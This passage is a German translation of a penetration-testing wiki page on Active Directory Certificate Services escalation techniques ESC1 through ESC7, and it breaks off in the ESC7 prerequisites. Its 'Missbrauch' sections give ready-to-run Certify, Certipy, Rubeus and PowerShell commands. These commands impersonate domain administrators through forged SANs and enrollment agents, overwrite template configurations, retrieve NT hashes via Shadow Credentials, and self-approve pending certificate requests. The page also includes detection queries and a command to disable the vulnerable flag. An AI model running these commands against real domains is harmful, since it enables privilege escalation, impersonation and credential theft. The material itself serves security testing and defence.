# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>AD-CS-Domäneneskalation

{{#include ../../../banners/hacktricks-training.md}}


**Dies ist eine Zusammenfassung der Abschnitte zu Eskalationstechniken in den Beiträgen:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Fehlerhaft konfigurierte Zertifikatvorlagen – ESC1

### <span class="translation-source-anchor" id="explanation"></span>Erklärung

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Fehlerhaft konfigurierte Zertifikatvorlagen – ESC1 erklärt

- **Die Enterprise-CA gewährt Benutzern mit geringen Berechtigungen Anmelderechte.**
- **Eine Genehmigung durch einen Manager ist nicht erforderlich.**
- **Es sind keine Signaturen von autorisiertem Personal erforderlich.**
- **Sicherheitsdeskriptoren für Zertifikatvorlagen sind zu großzügig konfiguriert und ermöglichen Benutzern mit geringen Berechtigungen, Anmelderechte zu erhalten.**
- **Zertifikatvorlagen sind so konfiguriert, dass sie EKUs definieren, die die Authentifizierung ermöglichen:**
  - Erweiterte Schlüsselverwendungskennungen (EKUs) wie Clientauthentifizierung (OID 1.3.6.1.5.5.7.3.2), PKINIT-Clientauthentifizierung (1.3.6.1.5.2.3.4), Smartcardanmeldung (OID 1.3.6.1.4.1.311.20.2.2), beliebiger Zweck (OID 2.5.29.37.0) oder keine EKU (SubCA) sind enthalten.
- **Die Vorlage erlaubt Anforderern, einen subjectAltName in die Zertifikatsignieranforderung (CSR) aufzunehmen:**
  - Active Directory (AD) priorisiert, sofern vorhanden, den subjectAltName (SAN) in einem Zertifikat zur Identitätsüberprüfung. Das bedeutet: Durch Angabe des SAN in einer CSR kann ein Zertifikat angefordert werden, um sich als beliebiger Benutzer auszugeben (z. B. als Domänenadministrator). Ob der Anforderer einen SAN angeben kann, wird im AD-Objekt der Zertifikatvorlage über die Eigenschaft `mspki-certificate-name-flag` festgelegt. Diese Eigenschaft ist eine Bitmaske. Wenn das Flag `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` gesetzt ist, darf der Anforderer den SAN angeben.

> [!CAUTION]
> Diese Einstellungen kennzeichnen eine mögliche ESC1-Vorlage, aber keinen vollständig umgesetzten Identitätsübernahmepfad. Prüfen Sie, ob der Zielprinzipal sich bei einer CA anmelden kann, die die Vorlage veröffentlicht, ob die CA-Anmeldung zulässig ist und ob das ausgestellte Zertifikat den Regeln für die starke SID-Zuordnung des Authentifizierungsendpunkts entspricht. Aktuelle, gepatchte KDCs können eine angeforderte UPN ablehnen, wenn die SID des Zertifikats nicht mit der des Ziels übereinstimmt; siehe [Microsofts Leitfaden zur Zertifikatzuordnung](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Anmelderechte für **Domänencomputer** können dazu führen, dass eine eigens vorbereitete Computeridentität berechtigt ist, selbst wenn der ursprüngliche Benutzer sich nicht anmelden kann. Bewerten Sie die Rechte des Computerprinzipals separat. Prüfen Sie `msPKI-Minimal-Key-Size`, bevor Sie eine Anforderung stellen: Eine Vorlage, die RSA-Schlüssel mit 4096 Bit voraussetzt, weist den 2048-Bit-Standard des Clients zurück. Eine in der Anforderung angegebene Ziel-SID kann eine SID-Abweichung nur dann beheben, wenn die CA und der KDC das resultierende Zertifikat und die Zuordnung akzeptieren; weder die Vorlagenflags noch ein Enroll-ACE allein belegen dies.

Diese Funktion ist mitunter aktiviert, um die spontane Generierung von HTTPS- oder Hostzertifikaten durch Produkte oder Bereitstellungsdienste zu ermöglichen, oder weil das Verständnis dafür fehlt.

Es wird darauf hingewiesen, dass beim Erstellen eines Zertifikats mit dieser Option eine Warnung ausgelöst wird. Dies ist nicht der Fall, wenn eine vorhandene Zertifikatvorlage (z. B. die Vorlage `WebServer`, für die `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` aktiviert ist) dupliziert und anschließend so geändert wird, dass sie eine Authentifizierungs-OID enthält.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Missbrauch

Um **verwundbare Zertifikatvorlagen zu finden** , können Sie Folgendes ausführen:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Um **diese Schwachstelle auszunutzen und sich als Administrator auszugeben** , könnte man Folgendes ausführen:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Anschließend können Sie das generierte **Zertifikat in das Format `.pfx` umwandeln** und es erneut zur **Authentifizierung mit Rubeus oder certipy** verwenden:<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Mit den Windows-Binärdateien „Certreq.exe“ und „Certutil.exe“ kann die PFX-Datei erstellt werden: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Die Zertifikatvorlagen im Konfigurationsschema der AD-Gesamtstruktur lassen sich aufzählen, indem man die folgende LDAP-Abfrage ausführt. Dabei werden insbesondere Vorlagen berücksichtigt, für die weder eine Genehmigung noch Signaturen erforderlich sind, die über eine EKU für Clientauthentifizierung oder Smartcardanmeldung verfügen und für die das Flag `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` aktiviert ist:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Fehlerhaft konfigurierte Zertifikatvorlagen – ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Erklärung

Das zweite Missbrauchsszenario ist eine Variante des ersten:

1. Die Unternehmenszertifizierungsstelle gewährt Benutzern mit geringen Berechtigungen Antragsrechte.
2. Die Anforderung einer Genehmigung durch einen Manager ist deaktiviert.
3. Auf die erforderlichen autorisierten Signaturen wird verzichtet.
4. Ein zu großzügiger Sicherheitsdeskriptor für die Zertifikatvorlage gewährt Benutzern mit geringen Berechtigungen Einschreibungsrechte.
5. **Die Zertifikatvorlage ist so definiert, dass sie die EKU „Any Purpose“ oder keine EKU enthält.**

Die **EKU „Any Purpose“** ermöglicht es einem Angreifer, ein Zertifikat für **jeden Zweck** zu erhalten, einschließlich Clientauthentifizierung, Serverauthentifizierung, Codesignierung usw. Dasselbe **bei ESC3 verwendete Verfahren** kann zur Ausnutzung dieses Szenarios eingesetzt werden.

Zertifikate **ohne EKUs**, die als untergeordnete CA-Zertifikate fungieren, lassen sich für **jeden Zweck** ausnutzen und können **auch zum Signieren neuer Zertifikate verwendet werden**. Ein Angreifer könnte daher mithilfe eines untergeordneten CA-Zertifikats beliebige EKUs oder Felder in den neuen Zertifikaten festlegen.

Neue Zertifikate für die **Domänenauthentifizierung** funktionieren jedoch nicht, wenn der untergeordneten CA im Objekt **`NTAuthCertificates`** nicht vertraut wird. Dies ist die Standardeinstellung. Ein Angreifer kann dennoch **neue Zertifikate mit beliebigen EKUs** und beliebigen Zertifikatswerten erstellen. Diese könnten für vielfältige Zwecke **missbraucht** werden (z. B. Codesignierung, Serverauthentifizierung usw.) und erhebliche Auswirkungen auf andere Anwendungen im Netzwerk haben, etwa SAML, AD FS oder IPSec.<sup>[[6]](#references)</sup>

Um Vorlagen zu ermitteln, die diesem Szenario im Konfigurationsschema der AD-Gesamtstruktur entsprechen, kann folgende LDAP-Abfrage ausgeführt werden:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Fehlerhaft konfigurierte Registrierungsagent-Vorlagen – ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Erklärung

Dieses Szenario ähnelt dem ersten und zweiten, aber **nutzt** eine **andere EKU** (Certificate Request Agent) und **2 verschiedene Vorlagen** (daher gelten 2 Anforderungssätze),

Die **EKU „Certificate Request Agent“** (OID 1.3.6.1.4.1.311.20.2.1), in der Microsoft-Dokumentation als **Enrollment Agent** bezeichnet, ermöglicht es einem Prinzipal, ein **Zertifikat** **zu beantragen** , und zwar **im Namen eines anderen Benutzers**.

Der **„Enrollment Agent“** beantragt ein solches **Vorlagenzertifikat** und verwendet das daraus resultierende **Zertifikat, um im Namen des anderen Benutzers eine CSR mitzuunterzeichnen**. Anschließend **sendet** er die **mitunterzeichnete CSR** an die Zertifizierungsstelle und beantragt ein **Vorlagenzertifikat** , das **„Beantragung im Namen eines anderen“ zulässt**, und die Zertifizierungsstelle stellt ein **Zertifikat für den „anderen“ Benutzer aus**.<sup>[[6]](#references)</sup>

**Anforderungen 1:**

- Die Unternehmenszertifizierungsstelle gewährt Benutzern mit geringen Berechtigungen Antragsrechte.
- Auf die Anforderung einer Genehmigung durch den Vorgesetzten wird verzichtet.
- Es ist keine Anforderung autorisierter Signaturen festgelegt.
- Der Sicherheitsdeskriptor der Zertifikatvorlage ist übermäßig freizügig und gewährt Benutzern mit geringen Berechtigungen Antragsrechte.
- Die Zertifikatvorlage enthält die EKU „Certificate Request Agent“ und ermöglicht dadurch, Zertifikate anderer Vorlagen im Namen anderer Prinzipale zu beantragen.

**Anforderungen 2:**

- Die Unternehmenszertifizierungsstelle gewährt Benutzern mit geringen Berechtigungen Antragsrechte.
- Die Genehmigung durch den Vorgesetzten wird umgangen.
- Eine Zielvorlage der Version 1 kann einen Enrollment Agent akzeptieren, ohne über neuere, granular abgestufte Steuerungen der Ausstellung zu verfügen. Bei Version 2 oder höher sollten die Anforderungen an die Ausstellung gemäß Anwendungsrichtlinie und die autorisierten Signaturen geprüft werden, anstatt die Vorlage allein aufgrund ihrer Version auszuschließen.
- Eine in der Zertifikatvorlage definierte EKU ermöglicht die Domänenauthentifizierung.
- Einschränkungen für Enrollment Agents werden auf der Zertifizierungsstelle nicht angewendet.

Die Zielvorlage muss außerdem von der ausgewählten Zertifizierungsstelle veröffentlicht sein, dem Zielkonto die Beantragung erlauben und die vorgesehene Verwendung zur Domänenauthentifizierung unterstützen. Prüfen Sie die erforderlichen Betreff-/SAN-Attribute für dieses Konto. Beispielsweise kann eine Vorlage, die den Betreff aus der E-Mail-Adresse in AD erstellt, kein Zertifikat für ein Konto ohne den erforderlichen Wert `mail` ausstellen. Ein Agent-Zertifikat allein erfüllt diese Anforderungen der Zielvorlage nicht.

### <span class="translation-source-anchor" id="abuse-1"></span>Missbrauch

Sie können [**Certify**](https://github.com/GhostPack/Certify) oder [**Certipy**](https://github.com/ly4k/Certipy) verwenden, um dieses Szenario auszunutzen:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Unternehmenszertifizierungsstellen können einschränken, welche **Benutzer** ein **Enrollment-Agent-Zertifikat** **erhalten** dürfen, in welchen Vorlagen Enrollment-**Agents** Anträge stellen dürfen und in wessen Namen der Enrollment Agent handeln darf (**Konten** ). Dies wird erreicht, indem das `certsrc.msc`-**Snap-In** geöffnet, mit der **rechten Maustaste auf die CA geklickt**, auf **Eigenschaften geklickt** und dann zur Registerkarte „Enrollment Agents“ **gewechselt** wird.

Es wird jedoch darauf hingewiesen, dass die **Standardeinstellung** für CAs „**Enrollment Agents nicht einschränken**“ lautet. Wenn Administratoren die Einschränkung für Enrollment Agents aktivieren und „Enrollment Agents einschränken“ festlegen, bleibt die Standardkonfiguration äußerst großzügig. Dadurch erhält **Jeder** Zugriff, um sich als beliebige Person für alle Vorlagen zu registrieren.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PowerShell-PoCs nur für Windows mit Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) demonstriert ESC1 und ESC2/ESC3 ohne Certify oder Certipy. Die Skripte erstellen mit der COM-API `X509Enrollment` einen exportierbaren 2048-Bit-RSA-Schlüssel, erstellen eine PKCS#10-Anforderung, ermitteln über LDAP den ersten `pKIEnrollmentService` und übermitteln die Anforderung über `CertificateAuthority.Request`, installieren die Antwort in `Cert:\CurrentUser\My` und exportieren eine Base64-codierte PFX-Datei. Das ESC1-Skript fügt einen vom Angreifer ausgewählten UPN-SAN hinzu (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, Wert `0xb`), während die ESC2/ESC3-Skripte das erste Zertifikat verwenden, um eine PKCS#7-Anforderung im Namen eines anderen zu signieren.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Die Skripte geben den Base64-Inhalt der **PFX** aus, die den privaten Schlüssel enthält und direkt mit Rubeus verwendet werden kann. Ersetzen Sie dies nicht durch `[Convert]::ToBase64String($cert.RawData)`: `RawData` codiert nur das öffentliche Zertifikat und kann die PKINIT-Anforderung nicht signieren.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Zugriffskontrolle für anfällige Zertifikatvorlagen – ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Erklärung**

Der **Sicherheitsdeskriptor** für **Zertifikatvorlagen** definiert die **Berechtigungen** , über die bestimmte **AD-Prinzipale** in Bezug auf die Vorlage verfügen.

Verfügt ein **Angreifer** über die erforderlichen **Berechtigungen** , eine **Vorlage** zu **ändern** und beliebige **ausnutzbare Fehlkonfigurationen** **einzuführen** , die in **vorherigen Abschnitten** einzurichten, kann dies eine Rechteausweitung ermöglichen.

Zu den wichtigen Berechtigungen für Zertifikatvorlagen gehören:<sup>[[6]](#references)</sup>

- **Owner:** Gewährt implizite Kontrolle über das Objekt und ermöglicht die Änderung beliebiger Attribute.
- **FullControl:** Gewährt vollständige Kontrolle über das Objekt, einschließlich der Möglichkeit, beliebige Attribute zu ändern.
- **WriteOwner:** Ermöglicht, den Besitzer des Objekts in einen vom Angreifer kontrollierten Prinzipal zu ändern.
- **WriteDacl:** Ermöglicht die Anpassung der Zugriffssteuerung und kann einem Angreifer FullControl gewähren.
- **WriteProperty:** Berechtigt zum Bearbeiten beliebiger Objekteigenschaften.

Prüfen Sie auch die DACL des `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`-Containers. Ein geeigneter `CreateChild`-ACE, der auf die Klasse [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c) beschränkt ist, oder umfassende Vollzugriffsrechte kommt als Grundlage für das Erstellen eines neuen Vorlagenobjekts infrage. [Microsoft dokumentiert](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44), dass der Container diese Vorlagenobjekte enthält. Prüfen Sie passende verweigernde ACEs und die Vererbung, bevor Sie feststellen, ob das Erstellen möglich ist. Eine erstellte Vorlage stellt nicht automatisch ein Zertifikat aus: Eine Zertifizierungsstelle muss sie veröffentlichen, der anfragende Sicherheitsprinzipal benötigt Einschreibeberechtigung, und das Zertifikat muss am Authentifizierungsendpunkt der vorgesehenen Identität zugeordnet werden.

### <span class="translation-source-anchor" id="abuse-2"></span>Missbrauch

Um Sicherheitsprinzipale mit Bearbeitungsrechten für Vorlagen und andere PKI-Objekte zu ermitteln, führe eine Enumeration mit Certify durch:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Ein Beispiel für eine Rechteausweitung wie die vorherige:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 liegt vor, wenn ein Benutzer Schreibrechte für eine Zertifikatvorlage hat. Dies kann beispielsweise dazu missbraucht werden, die Konfiguration der Zertifikatvorlage zu überschreiben und sie dadurch für ESC1 anfällig zu machen.

Eine Vorlage, die dem Antragsteller bereits erlaubt, den Antragsteller anzugeben, aber nur für die Serverauthentifizierung vorgesehen ist, ist für sich genommen keine Vorlage für die Benutzeranmeldung. Mit wirksamen Berechtigungen zur Vorlagensteuerung könnte ein Angreifer vor der Beantragung eines Zertifikats dessen Authentifizierungs-EKUs oder Anwendungsrichtlinien ändern; [Microsoft erläutert den Anmeldezweck der Smartcard-Logon-EKU](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Vergewissere dich, dass eine Zertifizierungsstelle die geänderte Vorlage veröffentlicht, der Antragsteller eine Einschreibung durchführen kann, Genehmigungs- und Signaturanforderungen erfüllt sind und das ausgestellte Zertifikat dem vorgesehenen Konto zugeordnet wird. Insbesondere weisen [gepatchte Domänencontroller im Modus „Full Enforcement“](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) Zertifikate ohne starke Zuordnung zurück; Das Hinzufügen einer Ziel-UPN zu einer Zertifikatanforderung umgeht diese Anforderung nicht.

Wie wir oben im Pfad sehen können, verfügt nur `JOHNPC` über diese Berechtigungen, aber unser Benutzer `JOHN` hat die neue `AddKeyCredentialLink`-Kante zu `JOHNPC`. Da diese Technik mit Zertifikaten zusammenhängt, habe ich auch diesen Angriff implementiert, der als [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab) bekannt ist.<sup>[[8]](#references)</sup> Hier ein kleiner Vorgeschmack auf Certipys Befehl `shadow auto`, mit dem sich der NT-Hash des Opfers abrufen lässt.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** kann die Konfiguration einer Zertifikatvorlage mit einem einzigen Befehl überschreiben. **Standardmäßig** **überschreibt** Certipy die Konfiguration, um die Vorlage **für ESC1 anfällig zu machen**. Mit dem Parameter **`-save-old` können wir auch die alte Konfiguration speichern**, was nützlich ist, um die Konfiguration nach unserem Angriff **wiederherzustellen** .

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Zugriffskontrolle für anfällige PKI-Objekte – ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Erklärung

Das weitreichende Geflecht miteinander verknüpfter ACL-basierter Beziehungen umfasst mehrere Objekte neben Zertifikatvorlagen und der Zertifizierungsstelle und kann die Sicherheit des gesamten AD-CS-Systems beeinflussen. Zu diesen Objekten, die die Sicherheit erheblich beeinträchtigen können, gehören:

- Das AD-Computerobjekt des Zertifizierungsstellenservers, das beispielsweise über S4U2Self oder S4U2Proxy kompromittiert werden kann.
- Der RPC/DCOM-Server der Zertifizierungsstelle.
- Jedes AD-Objekt oder jeder Container unterhalb des angegebenen Containerpfads `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Dieser Pfad umfasst unter anderem Container und Objekte wie den Container „Certificate Templates“, den Container „Certification Authorities“, das Objekt „NTAuthCertificates“ und den Container „Enrollment Services“.

Die Sicherheit des PKI-Systems kann beeinträchtigt werden, wenn es einem Angreifer mit geringen Berechtigungen gelingt, die Kontrolle über eine dieser kritischen Komponenten zu erlangen.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="editf_attributesubjectaltname2---esc6"></span>EDITF_ATTRIBUTESUBJECTALTNAME2 – ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Erklärung

Das Thema, das auch im [**Beitrag der CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) behandelt wird, geht auf die Auswirkungen des Flags **`EDITF_ATTRIBUTESUBJECTALTNAME2`** ein, wie von Microsoft beschrieben. Ist diese Konfiguration auf einer Zertifizierungsstelle (CA) aktiviert, können **benutzerdefinierte Werte** in den **alternativen Antragstellernamen** für **beliebige Anträge** aufgenommen werden, auch für solche, die aus Active Directory® erstellt wurden. Dadurch kann sich ein **Eindringling** über **beliebige Vorlagen** registrieren, die für die **Authentifizierung** in der Domäne eingerichtet sind – insbesondere über solche, die **Benutzern ohne erhöhte Berechtigungen** die Registrierung ermöglichen, wie die Standardvorlage „Benutzer“. Dadurch kann ein Zertifikat erlangt werden, mit dem sich der Eindringling als Domänenadministrator oder als **jede andere aktive Identität** innerhalb der Domäne authentifizieren kann.<sup>[[9]](#references)</sup>

**Hinweis**: Das Hinzufügen **alternativer Namen** zu einer Zertifikatsignierungsanforderung (CSR) über das Argument `-attrib "SAN:"` in `certreq.exe` (bezeichnet als „Name Value Pairs“) unterscheidet sich **von** der Ausnutzungsstrategie von SANs bei ESC1. Der Unterschied besteht darin, **wie Kontoinformationen eingebettet werden** – in einem Zertifikatsattribut statt in einer Erweiterung.

### <span class="translation-source-anchor" id="abuse-3"></span>Missbrauch

Um zu überprüfen, ob die Einstellung aktiviert ist, können Unternehmen den folgenden Befehl mit `certutil.exe` verwenden:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Dieser Vorgang nutzt im Wesentlichen den **Remotezugriff auf die Registrierung**; eine alternative Vorgehensweise wäre daher:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Tools wie [**Certify**](https://github.com/GhostPack/Certify) und [**Certipy**](https://github.com/ly4k/Certipy) können diese Fehlkonfiguration erkennen und ausnutzen:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Um diese Einstellungen zu ändern, kann der folgende Befehl von jeder beliebigen Arbeitsstation aus ausgeführt werden, sofern man über **Domänenadministratorrechte** oder gleichwertige Berechtigungen verfügt:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Um diese Konfiguration in Ihrer Umgebung zu deaktivieren, kann das Flag mit folgendem Befehl entfernt werden:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Nach den Sicherheitsupdates vom Mai 2022 enthalten neu ausgestellte **Zertifikate** eine **Sicherheitserweiterung** , die die Eigenschaft **`objectSid` des Antragstellers** umfasst. Bei ESC1 wird diese SID aus dem angegebenen SAN abgeleitet. Bei **ESC6** entspricht die SID jedoch der **`objectSid` des Antragstellers**, nicht dem SAN.\
> Für die Ausnutzung von ESC6 muss das System anfällig für ESC10 (schwache Zertifikatszuordnungen) sein, bei dem das **SAN gegenüber der neuen Sicherheitserweiterung bevorzugt wird**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Anfällige Zugriffskontrolle für Zertifizierungsstellen – ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Angriff 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Erklärung

Die Zugriffskontrolle für eine Zertifizierungsstelle wird über eine Reihe von Berechtigungen geregelt, die die Aktionen der CA steuern. Diese Berechtigungen lassen sich anzeigen, indem Sie `certsrv.msc` öffnen, mit der rechten Maustaste auf eine CA klicken, „Eigenschaften“ auswählen und anschließend zur Registerkarte „Sicherheit“ wechseln. Außerdem lassen sich Berechtigungen mithilfe des PSPKI-Moduls mit Befehlen wie dem folgenden auflisten:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Dies gibt Einblicke in die primären Rechte, nämlich **`ManageCA`** und **`ManageCertificates`**, die den Rollen „CA-Administrator“ bzw. „Zertifikatsmanager“ entsprechen.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Missbrauch

Wer über **`ManageCA`** -Rechte für eine Zertifizierungsstelle verfügt, kann als Prinzipal Einstellungen mithilfe von PSPKI remote ändern. Dazu gehört das Aktivieren des Flags **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , um die SAN-Angabe in beliebigen Vorlagen zu ermöglichen – ein entscheidender Aspekt bei der Rechteausweitung in einer Domäne.

Dieser Vorgang lässt sich mithilfe des Cmdlets **Enable-PolicyModuleFlag** aus PSPKI vereinfachen, sodass Änderungen ohne direkte Interaktion mit der grafischen Benutzeroberfläche vorgenommen werden können.

Mit **`ManageCertificates`** -Rechten können ausstehende Anforderungen genehmigt und damit die Schutzmaßnahme „Genehmigung durch den CA-Zertifikatsmanager“ umgangen werden.

Die Module **Certify** und **PSPKI** lassen sich kombinieren, um ein Zertifikat anzufordern, zu genehmigen und herunterzuladen:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Angriff 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Erklärung

> [!WARNING]
> Beim **vorherigen Angriff** wurden **`Manage CA`** -Berechtigungen verwendet, um das Flag **EDITF_ATTRIBUTESUBJECTALTNAME2** zu **aktivieren** und den **ESC6-Angriff** durchzuführen, dies hat jedoch keine Wirkung, bis der CA-Dienst (`CertSvc`) neu gestartet wird. Hat ein Benutzer das Zugriffsrecht `Manage CA`, darf er auch den **Dienst neu starten**. Das **bedeutet jedoch nicht, dass der Benutzer den Dienst remote neu starten kann**. Außerdem **funktioniert ESC6 in den meisten gepatchten Umgebungen möglicherweise nicht ohne Weiteres** , und zwar aufgrund der Sicherheitsupdates vom Mai 2022.

Daher wird hier ein weiterer Angriff vorgestellt.

Perquisites:

- Nur die Berechtigung **`ManageCA`**
- Berechtigung **`Manage Certificates`** (kann über **`ManageCA`** erteilt werden)
- Die Zertifikatvorlage **`SubCA`** muss **aktiviert** sein (kann über **`ManageCA`** aktiviert werden)

